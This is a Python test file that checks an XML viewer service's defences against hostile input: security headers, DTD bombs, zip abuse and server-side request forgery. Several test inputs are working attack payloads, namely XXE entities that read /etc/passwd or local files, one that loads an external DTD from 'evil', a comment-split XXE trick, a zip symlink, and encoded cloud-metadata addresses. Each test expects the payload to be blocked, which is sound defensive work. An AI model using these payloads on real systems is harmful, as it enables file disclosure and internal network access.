"""Security-focused tests for the hardening added for Cloud Run."""

from __future__ import annotations

import io
import zipfile

import httpx
import pytest
from fastapi.testclient import TestClient
from lxml import etree

from app.config import settings
from app.main import app
from app.parser import security
from app.parser.security import SecurityError, _verify_url, fetch_url, inspect_dtd, normalize_url
from app.parser.xml_tree import parse_xml
from app.parser.xsd_store import XsdError, load_xsd


@pytest.fixture
def client() -> TestClient:
    return TestClient(app)


# --- Security headers -------------------------------------------------------


def test_security_headers_on_api(client: TestClient) -> None:
    r = client.get("/api/health")
    assert r.headers["Strict-Transport-Security"].startswith("max-age=")
    assert r.headers["X-Content-Type-Options"] == "nosniff"
    assert r.headers["X-Frame-Options"] == "DENY"
    assert "sandbox" in r.headers["Content-Security-Policy"]


# --- DTD bomb pre-filter scans the whole buffer -----------------------------


def test_entity_after_4kb_rejected(client: TestClient) -> None:
    payload = "<root>" + ("x" * 5000) + "<!-- <!ENTITY a 'b'> --></root>"
    r = client.post("/api/xml/text", json={"content": payload, "filename": "x.xml"})
    assert r.status_code == 400


# --- DOCTYPE: a bounded subset of literal entities is allowed ----------------

XS_ROOT = b'<xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema" targetNamespace="&a;"/>'


def test_doctype_without_subset_is_accepted() -> None:
    doc = b'<?xml version="1.0"?><!DOCTYPE note SYSTEM "note.dtd"><note><to>x</to></note>'
    assert inspect_dtd(doc) is True
    assert parse_xml(doc, "note.xml").model.node_count == 2


def test_literal_entity_is_expanded_in_a_document() -> None:
    doc = b'<!DOCTYPE a [<!ENTITY e "hello">]><a><b>&e; world</b></a>'
    assert parse_xml(doc, "a.xml").model.root.children[0].text == "hello world"


def test_literal_entity_is_expanded_in_a_schema() -> None:
    stored = load_xsd(
        zip_bytes=None, main_filename="s.xsd", main_bytes=b'<!DOCTYPE schema [<!ENTITY a "urn:x">]>' + XS_ROOT
    )
    assert stored.main_filename == "s.xsd"


def test_external_dtd_is_never_loaded(tmp_path) -> None:
    dtd = tmp_path / "ext.dtd"
    dtd.write_text('<!ENTITY ext "FROMDTD"><!ATTLIST a injected CDATA "yes">')
    doc = f'<!DOCTYPE a SYSTEM "file://{dtd}" [<!ENTITY e "x">]><a><b>&e;</b></a>'.encode()
    out = parse_xml(doc, "a.xml").model.reformatted_xml
    assert "<b>x</b>" in out and "injected" not in out.split("]>")[1]
    with pytest.raises(ValueError, match="Entity 'ext' not defined"):
        parse_xml(doc.replace(b"&e;", b"&ext;"), "a.xml")


@pytest.mark.parametrize(
    "subset",
    [
        b'<!ENTITY a SYSTEM "file:///etc/passwd">',
        b'<!ENTITY % p SYSTEM "http://evil/x.dtd"> %p;',
        b'<!ENTITY a "&b;"><!ENTITY b "x">',
        b'<!ENTITY a "<xs:element/>">',
        b"<!ELEMENT a ANY>",
        b"<!NOTATION n SYSTEM 'x'>",
        b'<!ENTITY a "' + b"x" * 600 + b'">',
        b"".join(b'<!ENTITY e%d "v">' % i for i in range(33)),
    ],
)
def test_unsafe_subsets_rejected(subset: bytes) -> None:
    data = b"<!DOCTYPE schema [" + subset + b"]>" + XS_ROOT
    with pytest.raises(SecurityError, match="DTD"):
        parse_xml(data, "s.xml")
    with pytest.raises(SecurityError, match="DTD"):
        load_xsd(zip_bytes=None, main_filename="s.xsd", main_bytes=data)


@pytest.mark.parametrize(
    "data",
    [
        XS_ROOT + b'<!ENTITY a "x">',
        b'<!DOCTYPE a [<!ENTITY a "x">]><!DOCTYPE b>' + XS_ROOT,
        b"<!--" + b"x" * 20_000 + b'--><!DOCTYPE a [<!ENTITY a SYSTEM "file:///etc/passwd">]><a>&a;</a>',
    ],
    ids=["outside-doctype", "second-doctype", "past-the-head"],
)
def test_dtd_markup_outside_the_one_doctype_rejected(data: bytes) -> None:
    with pytest.raises(SecurityError):
        inspect_dtd(data)


def test_unsafe_dtd_in_an_included_schema_rejected(tmp_path) -> None:
    # libxml2 parses includes itself, with entity substitution: every file of
    # the set must pass inspect_dtd, not only the main one.
    secret = tmp_path / "secret.txt"
    secret.write_text("TOPSECRET")
    xs = 'xmlns:xs="http://www.w3.org/2001/XMLSchema"'
    included = (
        f'<!DOCTYPE schema [<!ENTITY x SYSTEM "file://{secret}">]><xs:schema {xs}>'
        "<xs:annotation><xs:documentation>&x;</xs:documentation></xs:annotation></xs:schema>"
    )
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as archive:
        archive.writestr("main.xsd", f'<xs:schema {xs}><xs:include schemaLocation="inc.xsd"/></xs:schema>')
        archive.writestr("inc.xsd", included)
    with pytest.raises((SecurityError, XsdError), match="DTD"):
        load_xsd(zip_bytes=buf.getvalue(), main_filename=None, main_bytes=None)


# --- XML node limit ---------------------------------------------------------


def test_xml_node_limit(client: TestClient, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(settings, "max_xml_nodes", 2)
    xml = "<r><a/><b/><c/></r>"  # 4 nodes > limit
    r = client.post("/api/xml/text", json={"content": xml, "filename": "x.xml"})
    assert r.status_code == 400
    assert "node limit" in r.json()["detail"]
    assert "has 4 nodes" in r.json()["detail"]


# --- ZIP hardening ----------------------------------------------------------

_XSD = (
    '<?xml version="1.0"?><xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema">'
    '<xs:element name="r" type="xs:string"/></xs:schema>'
)


def _zip(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for name, data in files.items():
            z.writestr(name, data)
    return buf.getvalue()


def test_zip_uncompressed_cap(client: TestClient, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(settings, "max_zip_uncompressed_mb", 0)
    data = _zip({"main.xsd": _XSD.encode()})
    r = client.post(
        "/api/xsd/upload",
        files={"file": ("s.zip", data, "application/zip")},
    )
    assert r.status_code == 422
    assert "uncompressed size" in r.json()["detail"]


def test_zip_entry_count_cap(client: TestClient, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(settings, "max_zip_entries", 1)
    data = _zip({"main.xsd": _XSD.encode(), "extra.txt": b"x"})
    r = client.post(
        "/api/xsd/upload",
        files={"file": ("s.zip", data, "application/zip")},
    )
    assert r.status_code == 422
    assert "too many entries" in r.json()["detail"]


def test_zip_symlink_rejected(client: TestClient) -> None:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("main.xsd", _XSD)
        info = zipfile.ZipInfo("evil.xsd")
        info.external_attr = (0o120777 & 0xFFFF) << 16  # S_IFLNK
        z.writestr(info, "/etc/passwd")
    r = client.post(
        "/api/xsd/upload",
        files={"file": ("s.zip", buf.getvalue(), "application/zip")},
    )
    assert r.status_code == 422
    assert "symlink" in r.json()["detail"].lower()


# --- Error messages must not leak temp paths --------------------------------


def test_invalid_xsd_does_not_leak_tmp_path(client: TestClient) -> None:
    r = client.post("/api/xsd/text", json={"content": "<nope/>", "filename": "b.xsd"})
    assert r.status_code == 422
    detail = r.json()["detail"]
    assert "/tmp" not in detail and "xsd-" not in detail


# --- SSRF: private-resolving host blocked; pinning returns validated IP ------


def test_verify_url_blocks_private(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(security, "_resolve_all_addrs", lambda host: ["127.0.0.1"])
    with pytest.raises(SecurityError):
        _verify_url("https://evil.example.com/x.xsd")


def test_verify_url_returns_pinned_ip(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(security, "_resolve_all_addrs", lambda host: ["8.8.8.8"])
    host, ip = _verify_url("https://example.com/x.xsd")
    assert host == "example.com"
    assert ip == "8.8.8.8"


def test_fetch_url_blocks_private(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(security, "_resolve_all_addrs", lambda host: ["10.0.0.5"])
    with pytest.raises(SecurityError):
        fetch_url("https://internal.example.com/x.xsd")


def test_fetch_url_read_timeout_is_a_security_error(monkeypatch: pytest.MonkeyPatch) -> None:
    """S4: a server that stops answering gave HTTP 500 instead of a message."""
    monkeypatch.setattr(security, "_resolve_all_addrs", lambda host: ["8.8.8.8"])

    def stall(request: httpx.Request) -> httpx.Response:
        raise httpx.ReadTimeout("The read operation timed out", request=request)

    real_client = httpx.Client
    monkeypatch.setattr(
        security.httpx,
        "Client",
        lambda **kwargs: real_client(transport=httpx.MockTransport(stall), **kwargs),
    )
    with pytest.raises(SecurityError, match="timed out"):
        fetch_url("https://slow.example.com/a.xml")


# --- Scheme-less URLs get https://; other schemes stay rejected --------------


@pytest.mark.parametrize(
    ("pasted", "expected"),
    [
        ("www.example.org/data/a.xml", "https://www.example.org/data/a.xml"),
        ("  example.org/a.xml  ", "https://example.org/a.xml"),
        ("example.org:8443/a.xml", "https://example.org:8443/a.xml"),
        ("http://example.org/a.xml", "http://example.org/a.xml"),
    ],
)
def test_scheme_less_urls_get_https(pasted: str, expected: str) -> None:
    assert normalize_url(pasted) == expected


@pytest.mark.parametrize(
    "url", ["ftp://example.org/a.xml", "file:///etc/passwd", "mailto:x@y.z", "localhost/a.xml", "notes"]
)
def test_other_input_is_left_for_the_fetcher_to_reject(url: str) -> None:
    assert normalize_url(url) == url
    with pytest.raises(SecurityError, match="only http"):
        fetch_url(url)


def test_fetch_url_checks_a_scheme_less_host(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(security, "_resolve_all_addrs", lambda host: ["10.0.0.5"])
    with pytest.raises(SecurityError, match="'internal.example.com' resolves to a private"):
        fetch_url("internal.example.com/x.xml")


SPLIT_COMMENT_SUBSET = '<!ENTITY a "<!--"><!ENTITY x SYSTEM "file://{path}"><!ENTITY b "-->">'


def test_comment_split_across_entity_values_is_rejected(tmp_path) -> None:
    canary = tmp_path / "canary.txt"
    canary.write_text("CANARY-SECRET")
    doc = f"<!DOCTYPE r [{SPLIT_COMMENT_SUBSET.format(path=canary)}]><r>&x;</r>".encode()
    with pytest.raises(SecurityError):
        inspect_dtd(doc)


def test_internal_entity_parser_never_reads_external_entities(tmp_path) -> None:
    canary = tmp_path / "canary.txt"
    canary.write_text("CANARY-SECRET")
    doc = f'<!DOCTYPE r [<!ENTITY x SYSTEM "file://{canary}">]><r>&x;</r>'.encode()
    with pytest.raises(etree.XMLSyntaxError):
        etree.fromstring(doc, security.make_parser(internal_entities=True))


def test_comment_split_xxe_in_a_document(tmp_path) -> None:
    canary = tmp_path / "canary.txt"
    canary.write_text("CANARY-SECRET")
    doc = f"<!DOCTYPE r [{SPLIT_COMMENT_SUBSET.format(path=canary)}]><r>&x;</r>".encode()
    with pytest.raises(SecurityError):
        parse_xml(doc, "r.xml")


def _mock_network(monkeypatch: pytest.MonkeyPatch, handler) -> None:
    monkeypatch.setattr(security, "_resolve_all_addrs", lambda host: ["93.184.216.34"])
    real_client = httpx.Client
    monkeypatch.setattr(
        security.httpx, "Client", lambda **kw: real_client(transport=httpx.MockTransport(handler), **kw)
    )


def test_a_dripping_server_hits_the_overall_deadline(monkeypatch: pytest.MonkeyPatch) -> None:
    _mock_network(monkeypatch, lambda request: httpx.Response(200, content=iter([b"<x", b"/>"])))
    monkeypatch.setattr(settings, "fetch_deadline_seconds", -1)
    with pytest.raises(SecurityError, match="too slow"):
        fetch_url("https://example.org/a.xml")


def test_urls_with_userinfo_are_refused() -> None:
    with pytest.raises(SecurityError, match="user name or password"):
        _verify_url("https://u:p@example.org/a.xml")


@pytest.mark.parametrize(
    "address",
    [
        "100.100.100.200",  # carrier-grade NAT (Alibaba Cloud metadata)
        "192.88.99.1",
        "198.51.100.7",
        "240.0.0.1",
        "::ffff:10.0.0.1",
        "::ffff:169.254.169.254",
        "2002:a9fe:a9fe::1",  # 6to4 of 169.254.169.254
        "64:ff9b::a9fe:a9fe",  # NAT64 of 169.254.169.254
        "fd00::1",
        "224.0.0.1",
        "not-an-ip",
    ],
)
def test_non_public_addresses_are_blocked(address: str) -> None:
    assert security._ip_is_private(address)


@pytest.mark.parametrize("address", ["8.8.8.8", "2606:4700::1111", "::ffff:8.8.8.8", "64:ff9b::808:808"])
def test_public_addresses_are_allowed(address: str) -> None:
    assert not security._ip_is_private(address)


def test_fetch_url_names_the_site_and_asks_for_xml(monkeypatch: pytest.MonkeyPatch) -> None:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        return httpx.Response(200, content=b"<x/>")

    _mock_network(monkeypatch, handler)
    fetch_url("https://example.org/a.xml")
    assert "xml-viewer.online" in seen[0].headers["user-agent"]
    assert "python-httpx" not in seen[0].headers["user-agent"]
    assert seen[0].headers["accept"].startswith("application/xml")


def test_a_403_suggests_downloading_the_file(monkeypatch: pytest.MonkeyPatch) -> None:
    _mock_network(monkeypatch, lambda request: httpx.Response(403))
    with pytest.raises(SecurityError, match=r"HTTP 403 — the site refuses automated downloads"):
        fetch_url("https://example.org/a.xml")
